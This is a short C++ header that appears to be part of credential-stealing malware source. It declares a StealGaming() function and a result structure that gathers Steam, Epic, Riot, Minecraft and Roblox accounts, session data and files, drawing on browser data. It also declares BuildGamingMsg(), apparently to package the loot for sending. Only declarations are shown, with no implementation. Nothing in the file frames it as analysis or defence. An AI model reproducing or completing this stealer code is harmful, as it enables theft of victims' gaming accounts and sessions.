#pragma once
#include <string>
#include <vector>
#include <cstdint>
#include "browser.h"

struct GamingFile {
    std::string rel;
    std::vector<uint8_t> data;
};

struct GamingOut {
    bool found = false;
    long nsteam = 0;
    long nepic = 0;
    long nriot = 0;
    long nmc = 0;
    long nother = 0;
    long nroblox = 0;
    long nfiles = 0;
    std::vector<std::string> accounts;
    std::string roblox;
    std::string sessions;
    std::vector<GamingFile> files;
    std::string summary;
};


GamingOut StealGaming(const BrowserOut* brow = nullptr);
std::string BuildGamingMsg(const GamingOut& g);
